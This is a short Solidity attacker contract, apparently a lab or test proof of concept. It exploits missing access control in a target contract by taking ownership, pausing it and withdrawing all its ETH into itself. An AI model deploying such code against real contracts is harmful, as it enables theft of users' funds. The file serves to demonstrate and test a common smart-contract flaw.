// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IAccessControlTarget {
    function setOwner(address newOwner) external;
    function setPaused(bool _paused) external;
    function withdrawAll() external;
}

contract AttackerAccessControl {
    IAccessControlTarget public target;

    constructor(address targetAddress) {
        target = IAccessControlTarget(targetAddress);
    }

    // Attack 1: Take ownership of the vulnerable contract
    function attackSetOwner() external {
        target.setOwner(address(this));
    }

    // Attack 2: Pause the vulnerable contract
    function attackPause() external {
        target.setPaused(true);
    }

    // Attack 3: Withdraw all funds from the vulnerable contract
    function attackWithdrawAll() external {
        target.withdrawAll();
    }

    // Receive stolen ETH
    receive() external payable {}
}
